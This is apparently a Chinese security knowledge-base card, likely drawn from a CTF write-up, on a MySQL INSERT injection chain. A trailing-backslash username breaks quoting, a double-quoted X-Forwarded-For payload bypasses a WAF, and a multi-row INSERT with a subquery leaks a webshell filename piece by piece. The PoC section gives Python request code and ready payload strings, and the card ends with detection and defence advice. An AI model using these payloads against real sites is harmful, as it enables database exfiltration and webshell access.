---
id: web-generic-sqli-insert-username-backslash-escape-shift-xff-double-quote-subquery-readback
title: INSERT 注入组合：转义用户名尾部反斜杠使 `'$user'` 闭合引号失效，把 XFF(ip) 字段抬进 SQL 语法层；WAF 只拦单引号/反斜杠时改用双引号字符串，多行 INSERT 把子查询结果写进已知用户行后经列表截断逐段回读
type: scenario
domain: web
path: web/generic/sqli
technique: insert-sqli-username-trailing-backslash-shift-xff-double-quote-subquery-readback
tags:
- php
- sqli
- mysql
- insert
- x-forwarded-for
- waf-bypass
- second-order
- double-quote
- subquery
- readback
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1461
  verified_at: '2026-12-21T07:21:10+08:00'
  notes: 已对照原文注入脚本核对；用户名尾反斜杠转义错位、XFF 双引号字符串绕 WAF、多行 INSERT 子查询写入 llrr 行、index 十位截断逐 9 位回读的步骤与 PoC 一致；二次注入截断环节为原文推测，卡内已注明且 confidence=medium。
url: /docs/web/generic/sqli/web-generic-sqli-insert-username-backslash-escape-shift-xff-double-quote-subquery-readback/
draft: false
kb_aliases:
- 用户名尾反斜杠 转义错位注入
- X-Forwarded-For INSERT 注入
- 双引号字符串绕 WAF
- 多行 INSERT 注入 子查询回显
- 二次注入 悬空反斜杠 用户名
- getip XFF insert sqli
---

# 一句话结论

上传记录接口把 session 里的转义用户名和 `X-Forwarded-For` 取到的 ip 直接拼进 `INSERT INTO picture (name, ip, filename) VALUES ('$user', '$ip', '$filename')`；WAF 只拦 ip 中的单引号和反斜杠，ip 又被单引号包裹，本无法闭合。提交尾部带 `\` 的用户名后，`'$user'` 的闭合单引号被转义、字面量延续吞掉 `, ` 并在 `'$ip'` 的起始引号处才闭合，于是 ip 的值落到 SQL 语法层；用 MySQL 双引号字符串避开 WAF，` ,1,1),("llrr",1,<子查询>)#` 把 INSERT 变成多行插入，把子查询结果写成用户 llrr 的一条记录，再登录 llrr 从「只显示 10 位」的上传列表里每次读 9 位文件名（随机分 9 段逐次取）——最终拿到随机命名的 webshell 文件名。

# 原理

- **source**：`upload.php` 里 `$db->insert($_SESSION['username'], getip(), $newname)`；`getip()` 的 ip 来自 `X-Forwarded-For`（原文：index 输出的 ip 可被 XFF 覆盖、每次都会取），入口处对 ip 调 `waf($ip)`，但只拦单引号 `'` 和反斜杠 `\`（双引号、括号、逗号、`#` 都不拦）。
- **sink**：三字段 INSERT `insert into picture (name, ip, filename) values ('$user', '$ip', '$filename')`（原文按现象推测的表/列，注入脚本从 `picture` 取 `filename`、按 `name` 过滤）；`$user` 是登录时转义后进 session 的用户名（单引号、双引号、反斜杠会被转义，如 `aaa'` → `aaa\'`）。
- **转义错位（本卡关键）**：登录用户名取「尾部带单个 `\`」的值（原文 PoC 用户名 `teststeststests1234\`）。拼接后 `'$user'` 的闭合单引号被这个 `\` 转义掉，字面量跨过模板的 `, '` 继续，直到 `'$ip'` 的**起始**引号才闭合——即字面量值变成 `<user 内容>', `，而 ip 的值从此处开始按 SQL 解析。若 session 中的转义值原样带成对 `\\` 入 SQL，插入本应合法不注入；原文把该现象归因为「数据库 username 长度 25 的截断把 `\` 的转义破坏（二次注入）」，但未给出 login.php 源码，截断/回读细节属原文推测（confidence 因此为 medium），可确认的是实测用户名尾 `\` 使闭合引号失效。
- **闭合与多行 INSERT**：在字面量于 ip 起始引号处闭合后，ip 载荷以 `,1,1)` 开头——补上第一元组（name=上面被吞出来的字面量, ip=1, filename=1）并闭合；随后 `,("llrr",1,<子查询>)` 是第二个元组；末尾 `#` 注释掉模板剩余部分（`'$ip'` 的闭合引号、`, '$filename')`）。整条语句变成两行插入：第一行无害，第二行的 filename 是子查询结果。
- **双引号字符串绕 WAF**：ip 里不能出现 `'` 和 `\`，载荷中的字符串全部写成 `"llrr"`、`"rrr"`——MySQL 默认 `sql_mode` 不含 `ANSI_QUOTES` 时双引号就是字符串字面量，等价于单引号。
- **子查询取值**：`(select(mid(filename,9*i+1,9))from(select(filename)from(picture)where(name="rrr")limit 19,1)a)`——从用户 rrr（攻击者先上传 webshell 的账号）的记录里取 filename 的第 9i+1~9i+9 位；先注 `length(filename)` 得长度。
- **回读**：index.php 列出当前登录用户的记录，但文件名只显示 10 位（「不完整」）；注入出的第二行属于已知用户 llrr，登录 llrr 后列表会把 9 位片段显示出来，脚本解析响应逐段拼接，最终得到 `<随机名>.php` 的完整文件名 → 访问 webshell。

# 触发条件

- 存在拼接式 INSERT，字段之一是请求头（如 XFF 经 getip() 得到的 ip），且该字段被单引号包裹。
- 同一语句的另一个字段（如 username）来自登录/会话，转义后经存储环节出现「悬空反斜杠」（奇偶性被破坏），使包裹引号被转义。
- ip 上的 WAF 只拦单引号/反斜杠（或可用双引号替代单引号的 MySQL 默认模式）。
- 数据库为 MySQL（`#` 注释、双引号字符串、多行 INSERT、子查询）。
- 应用有可回读注入结果的展示面（本例：登录另一账号看上传播记录，且有截断）。

# 利用步骤

1. 确认 ip 来自 XFF 且有 WAF（测 `'`、`\` 被拦，双引号可用），确认 `waf($ip)` 的拦截字符集。
2. 注册/登录一个「尾部带 `\`」的用户名（如 `teststeststests1234\`），验证其进入 session 后拼接的 INSERT 能让字面量跨界。
3. 在 XFF 头放入 `,1,1),("llrr",1,<子查询>)#` 形状的载荷（字符串全用双引号），触发一次上传（内容不限）。
4. 先用 `select(length(filename))...` 注出目标文件名长度，再按 `mid(filename,9*i+1,9)` 循环取 9 位片段。
5. 每次注入后用用户名 llrr 登录，从 index 上传列表读出该 9 位片段；拼出完整随机文件名后访问 webshell。

# PoC

```python
# 1) 尾部带单个反斜杠的用户名进 session
username = "teststeststests1234\\"

# 2) XFF 注入载荷（无单引号/反斜杠；字符串用 MySQL 双引号）
sub = '(select(mid(filename,{s},9))from(select(filename)from(picture)where(name="rrr")limit 19,1)a)'
payload = ',1,1),("llrr",1,{})#'.format(sub.format(s=9*0+1))
header = {"X-Forwarded-For": payload}
requests.post(url + "/upload.php", headers=header, files={"upfile": open("test.txt","rb")}, cookies=cookie)

# 3) 被注入后的 SQL 形态：
# insert into picture (name, ip, filename) values ('teststeststests1234\', ',1,1),("llrr",1,(select ...))#', '<rand64>.php')
#   -> 第一元组 ('teststeststests1234', ', 1, 1)；第二元组 ("llrr", 1, <子查询结果>)

# 4) 用户名 llrr 登录 -> index 列表只显示 10 位 -> 逐段拼出 rrr 的随机文件名
```

```text
# 注出长度（先），再按 mid 分段：
,1,1),("llrr",1,(select(length(filename))from(select(filename)from(picture)where(name="rrr")limit 19,1)a))#
,1,1),("llrr",1,(select(mid(filename,10,9))from(select(filename)from(picture)where(name="rrr")limit 19,1)a))#
```

# 变体与关联

- **只拦单引号的 WAF**：双引号字符串是通用替代；若 `sql_mode` 开了 `ANSI_QUOTES` 则双引号变标识符，此招失效（可改用十六进制字面量 `0x...` 或 `char()`）。
- **没有 XFF 字段时**：同样思路可用于任何「别名/备注/引用号」字段——只要包裹引号被前一个字段的悬空 `\` 转义掉。
- [[web-generic-sqli-mysql-column-truncation-backslash-pair-dangling]]：同一类「悬空反斜杠二次注入」原理卡（列宽截断吃掉 `\\` 对的一半）；本卡是它在「用户名 + XFF INSERT」场景里的完整利用链，并叠加了多行 INSERT 子查询回写 + 截断列表回读。
- [[web-generic-sqli-http-header-injection]]：XFF/UA 等请求头作为注入点的通用卡；本卡是 XFF 被 WAF/引号包住时借助转义错位才打得通的具体场景。
- [[web-generic-sqli-jizhicms-message-getip-cdn-src-ip-insert]]、[[web-generic-sqli-lylme-client-ip-insert-timeblind]]：getip 信任请求头拼 INSERT 的同族案例（那两张是 ip 值未经转义直接闭合，本卡 ip 不能出单引号、靠用户名字段错位）。
- [[web-generic-file-upload-php-shebang-mime-content-type-extension-trailing-space-trim]]：同文上传卡，本卡的最终目的就是读出该方法落盘的随机 `.php` 文件名。

# 检测与防御

- 检测：登录用户名以 `\` 结尾或含异常反斜杠；XFF 头含 `(`、`)`、`,`、`#`、`"` 或子查询关键字；INSERT 语句里出现双引号字符串常量；单条 INSERT 出现多个 `(...)` 值组。
- 防御：全部使用参数化查询/预编译（PDO prepared statement）；ip 以 `filter_var(FILTER_VALIDATE_IP)` 校验后再入库；用户名存储与拼接前统一规范化（`trim` 后长度按字节截断到列宽、禁止 `\` 结尾）；对请求头做 WAF 覆盖（含单引号/反斜杠/双引号）仅作辅助；错误不回显、列表输出不截断（截断反而成了逐字符回读的信道）；最小权限数据库账号。
